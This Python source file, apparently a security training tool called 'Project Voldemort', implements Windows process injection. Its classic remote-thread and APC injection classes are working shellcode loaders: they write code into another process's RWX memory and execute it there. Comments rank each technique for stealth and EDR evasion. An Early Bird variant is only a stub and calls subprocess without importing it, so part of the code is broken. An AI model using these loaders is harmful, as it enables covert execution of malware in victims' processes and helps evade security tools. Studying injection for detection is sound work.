"""
Project Voldemort - Process Injection (Shellcode Loader)
=========================================================
Demonstrates various process injection techniques for executing code
in the context of another process. Common malware technique.

EDUCATIONAL USE ONLY - Understanding these techniques helps defenders.
"""

import ctypes
from ctypes import wintypes
import struct

# ==================== CONSTANTS ====================
PAGE_EXECUTE_READWRITE = 0x40
MEM_COMMIT = 0x1000
MEM_RESERVE = 0x2000
PROCESS_ALL_ACCESS = 0x1F0FFF

# ==================== SHELLCODE EXAMPLES ====================
# MessageBox shellcode (x64) - Harmless demo payload
DEMO_SHELLCODE = bytes([
    0x48, 0x31, 0xC9,                    # xor rcx, rcx
    0x48, 0x31, 0xD2,                    # xor rdx, rdx  
    0x4D, 0x31, 0xC0,                    # xor r8, r8
    0x4D, 0x31, 0xC9,                    # xor r9, r9
    0x48, 0x83, 0xEC, 0x28,              # sub rsp, 0x28
    0x48, 0xB8,                          # mov rax, <addr>
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  # MessageBoxA address placeholder
    0xFF, 0xD0,                          # call rax
    0x48, 0x83, 0xC4, 0x28,              # add rsp, 0x28
    0xC3                                  # ret
])

# ==================== INJECTION TECHNIQUES ====================
class ClassicInjection:
    """
    Classic Remote Thread Injection:
    1. OpenProcess
    2. VirtualAllocEx (allocate memory in target)
    3. WriteProcessMemory (write shellcode)
    4. CreateRemoteThread (execute shellcode)
    """
    
    def __init__(self):
        self.kernel32 = ctypes.windll.kernel32
    
    def inject(self, target_pid, shellcode):
        """Inject shellcode into target process"""
        print(f"[*] Classic Injection into PID: {target_pid}")
        
        # Step 1: Open target process
        h_process = self.kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, target_pid)
        if not h_process:
            print(f"[-] OpenProcess failed: {self.kernel32.GetLastError()}")
            return False
        print(f"[+] Process handle: {h_process}")
        
        # Step 2: Allocate memory in target
        remote_memory = self.kernel32.VirtualAllocEx(
            h_process,
            None,
            len(shellcode),
            MEM_COMMIT | MEM_RESERVE,
            PAGE_EXECUTE_READWRITE
        )
        if not remote_memory:
            print(f"[-] VirtualAllocEx failed: {self.kernel32.GetLastError()}")
            return False
        print(f"[+] Allocated memory at: {hex(remote_memory)}")
        
        # Step 3: Write shellcode
        bytes_written = ctypes.c_size_t(0)
        if not self.kernel32.WriteProcessMemory(
            h_process,
            remote_memory,
            shellcode,
            len(shellcode),
            ctypes.byref(bytes_written)
        ):
            print(f"[-] WriteProcessMemory failed: {self.kernel32.GetLastError()}")
            return False
        print(f"[+] Written {bytes_written.value} bytes")
        
        # Step 4: Create remote thread (DETECTION POINT!)
        h_thread = self.kernel32.CreateRemoteThread(
            h_process,
            None,
            0,
            remote_memory,
            None,
            0,
            None
        )
        if not h_thread:
            print(f"[-] CreateRemoteThread failed: {self.kernel32.GetLastError()}")
            return False
        print(f"[+] Remote thread created: {h_thread}")
        
        return True


class APCInjection:
    """
    APC (Asynchronous Procedure Call) Injection:
    Instead of CreateRemoteThread, queue an APC to an existing thread.
    Stealthier because no new thread is created.
    """
    
    def __init__(self):
        self.kernel32 = ctypes.windll.kernel32
        self.ntdll = ctypes.windll.ntdll
    
    def inject(self, target_pid, target_tid, shellcode):
        """Inject via APC queue"""
        print(f"[*] APC Injection into PID: {target_pid}, TID: {target_tid}")
        
        # Open process
        h_process = self.kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, target_pid)
        if not h_process:
            return False
        
        # Allocate and write
        remote_memory = self.kernel32.VirtualAllocEx(
            h_process, None, len(shellcode),
            MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE
        )
        
        self.kernel32.WriteProcessMemory(
            h_process, remote_memory, shellcode, len(shellcode), None
        )
        
        # Open target thread
        THREAD_SET_CONTEXT = 0x0010
        THREAD_GET_CONTEXT = 0x0008
        THREAD_SUSPEND_RESUME = 0x0002
        
        h_thread = self.kernel32.OpenThread(
            THREAD_SET_CONTEXT | THREAD_GET_CONTEXT | THREAD_SUSPEND_RESUME,
            False, target_tid
        )
        if not h_thread:
            print(f"[-] OpenThread failed")
            return False
        
        # Queue APC
        if not self.kernel32.QueueUserAPC(remote_memory, h_thread, None):
            print(f"[-] QueueUserAPC failed")
            return False
        
        print("[+] APC queued successfully")
        print("[*] Shellcode will execute when thread enters alertable wait state")
        return True


class EarlyBirdInjection:
    """
    Early Bird APC Injection:
    1. Create suspended process
    2. Write shellcode to new process
    3. Queue APC to main thread before it runs
    4. Resume process - APC executes first!
    
    Very stealthy - injects before any EDR hooks are applied.
    """
    
    def __init__(self):
        self.kernel32 = ctypes.windll.kernel32
    
    def inject(self, target_exe, shellcode):
        """Early Bird injection into newly created process"""
        print(f"[*] Early Bird Injection: Creating suspended {target_exe}")
        
        # Create process suspended
        CREATE_SUSPENDED = 0x00000004
        
        startup_info = subprocess.STARTUPINFO()
        startup_info.dwFlags = 0
        
        # Would use CreateProcess with CREATE_SUSPENDED flag
        # Then write shellcode and queue APC before resuming
        
        print("[!] DEMO MODE - Not actually creating process")
        print(f"    Would create: {target_exe} (SUSPENDED)")
        print(f"    Would allocate {len(shellcode)} bytes in new process")
        print(f"    Would queue APC to main thread")
        print(f"    Would resume process -> Shellcode executes first!")
        return True


# ==================== DEMO ====================
def demonstrate_techniques():
    """Show available injection techniques"""
    print("=" * 60)
    print("  PROJECT VOLDEMORT - Process Injection Techniques")
    print("=" * 60 + "\n")
    
    techniques = {
        "Classic Remote Thread": {
            "method": "CreateRemoteThread",
            "stealth": "Low (new thread visible)",
            "detection": "Easy (common IoC)"
        },
        "APC Injection": {
            "method": "QueueUserAPC to existing thread",
            "stealth": "Medium (no new thread)",
            "detection": "Moderate (requires alertable state)"
        },
        "Early Bird": {
            "method": "APC before process initialization",
            "stealth": "High (pre-EDR hook)",
            "detection": "Hard (looks like normal startup)"
        },
        "Process Hollowing": {
            "method": "Replace suspended process memory",
            "stealth": "High (legitimate process image)",
            "detection": "Hard (memory vs disk mismatch)"
        }
    }
    
    for name, info in techniques.items():
        print(f"[*] {name}")
        print(f"    Method: {info['method']}")
        print(f"    Stealth: {info['stealth']}")
        print(f"    Detection: {info['detection']}")
        print()
    
    print("[*] Demo shellcode (harmless - just demonstrates allocation):")
    print(f"    Size: {len(DEMO_SHELLCODE)} bytes")
    print(f"    Hex: {DEMO_SHELLCODE[:16].hex()}...")


if __name__ == "__main__":
    demonstrate_techniques()
